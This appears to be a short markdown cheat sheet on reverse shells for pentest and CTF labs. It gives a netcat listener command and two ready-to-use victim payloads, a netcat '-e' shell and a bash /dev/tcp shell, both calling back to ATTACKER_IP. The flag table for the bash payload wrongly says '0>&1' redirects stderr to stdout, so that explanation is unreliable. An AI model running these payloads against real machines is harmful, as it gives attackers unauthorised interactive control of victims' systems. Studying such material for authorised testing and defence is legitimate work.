# Reverse Shell

A **Reverse Shell** is a technique where a compromised machine initiates an outbound connection to an attacker-controlled machine, providing remote interactive access.

Unlike a bind shell (where the attacker connects to the target), in a reverse shell the victim establishes the connection — making it more effective in environments with restrictive firewalls.

Common scenarios:
- Penetration testing
- HackTheBox / CTF labs
- Red Team simulations
- Post-RCE exploitation

---

## Listener (Attacker Machine)

```bash
rlwrap nc -nlvp <PORT>
```

| Flag | Meaning |
|---|---|
| `-n` | No DNS resolution |
| `-l` | Listen mode |
| `-v` | Verbose |
| `-p` | Port |

> `rlwrap` gives you arrow keys and history inside the shell.

---

## Payloads (Victim Machine)

### 1. Netcat with `-e`

```bash
nc -e /bin/bash <ATTACKER_IP> <PORT>
```

> Requires a version of netcat that supports `-e`.

---

### 2. Bash TCP

```bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
```

| Part | Meaning |
|---|---|
| `-i` | Interactive shell |
| `/dev/tcp/` | TCP redirection built into bash |
| `0>&1` | Redirect stderr to stdout |

---

## Comparison: Reverse vs Bind

| Type | Who Initiates | Best For |
|---|---|---|
| Reverse Shell | Victim | Environments with restrictive firewalls |
| Bind Shell | Attacker | Internal networks |

---

## References

- [pentestmonkey Reverse Shell Cheat Sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
